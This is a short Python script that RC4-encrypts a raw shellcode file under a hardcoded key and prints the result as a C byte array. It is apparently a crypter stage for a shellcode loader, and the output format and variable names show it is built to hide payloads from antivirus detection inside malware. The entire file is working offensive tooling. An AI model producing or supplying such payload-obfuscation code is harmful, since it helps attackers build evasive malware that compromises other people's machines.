import sys

KEY = b"PaiN05!2026"

def rc4(key, data):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = bytearray()
    for byte in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(byte ^ S[(S[i] + S[j]) % 256])
    return out

if len(sys.argv) < 2:
    print(f"Usage: python rc4.py <payload.bin>")
    sys.exit(1)

with open(sys.argv[1], "rb") as f:
    shellcode = bytearray(f.read())

encrypted = rc4(KEY, shellcode)

print(f"[*] Key      : {KEY.decode()}")
print(f"[*] Plaintext: {len(shellcode)} bytes")
print(f"[*] Encrypted: {len(encrypted)} bytes\n")

print("BYTE sc[] = {", end="")
for i, b in enumerate(encrypted):
    if i % 16 == 0:
        print("\n\t", end="")
    print(f"0x{b:02x}", end="")
    if i != len(encrypted) - 1:
        print(",", end="")
print("\n};")
